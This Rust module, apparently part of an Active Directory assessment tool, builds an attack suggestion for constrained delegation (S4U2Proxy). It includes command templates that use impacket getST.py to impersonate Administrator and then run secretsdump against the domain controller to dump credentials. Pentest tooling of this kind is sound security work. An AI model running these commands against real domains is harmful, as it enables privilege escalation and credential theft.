use super::*;

pub(super) fn append(
    result: &ScanResult,
    dc: &str,
    domain: &str,
    suggestions: &mut Vec<AttackSuggestion>,
) {
    // Constrained delegation (S4U2Proxy) - if service account is compromised
    if let Some(ref l5) = result.l5 {
        if !l5.constrained_deleg.is_empty() {
            let f = &l5.constrained_deleg[0];
            suggestions.push(AttackSuggestion {
                id:       "constrained-deleg-s4u2proxy",
                title:    "Constrained delegation - S4U2Proxy impersonation",
                severity: "HIGH",
                tool:     "impacket getST.py",
                command:  format!(
                    "# Step 1: get service ticket impersonating Administrator\n\
                    getST.py -spn {spn} -impersonate Administrator {domain}/{svc}:pass\n\
                    # Step 2: set KRB5CCNAME and use the ticket\n\
                    export KRB5CCNAME=Administrator.ccache\n\
                    impacket-secretsdump -k -no-pass {domain}/{svc}@{dc}",
                    spn    = sh_quote(f.targets.first().map(|s| s.as_str()).unwrap_or("cifs/DC$")),
                    domain = domain,
                    svc    = sh_quote(&f.account),
                    dc     = dc
                ),
                why:      format!("'{}' has constrained delegation to {:?} - if compromised, can impersonate any user via S4U2Proxy",
                    f.account, f.targets),
            });
        }
    }
}
